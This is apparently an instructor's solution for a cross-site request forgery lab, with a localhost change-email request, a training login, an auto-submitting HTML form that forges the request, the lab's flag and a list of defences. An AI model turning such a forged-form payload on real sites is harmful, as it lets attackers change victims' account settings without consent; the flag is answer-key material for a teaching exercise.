# Lab 5 — Instructor Solution

Training account:
`alice / Alice2025!`

Normal request:
```http
POST /change-email HTTP/1.1
Host: 127.0.0.1:5000
Content-Type: application/x-www-form-urlencoded

email=new@example.local
```

Notice that there is no CSRF token.

A harmless local proof-of-concept page is:

```html
<form action="http://127.0.0.1:5000/change-email" method="POST">
  <input type="hidden" name="email" value="csrf-demo@example.local">
</form>
<script>document.forms[0].submit()</script>
```

If Alice is authenticated and opens the local attacker page, the browser can include Alice's session cookie with the cross-site request. The vulnerable endpoint accepts the request because it only checks whether Alice is authenticated.

Expected result:
```text
Alice's email → csrf-demo@example.local
```

Flag:
`FLAG{csrf_state_change}`

Secure design:
- Require a server-validated CSRF token.
- Consider Origin/Referer validation.
- Use SameSite cookies as defense-in-depth.
- Require re-authentication for highly sensitive actions.
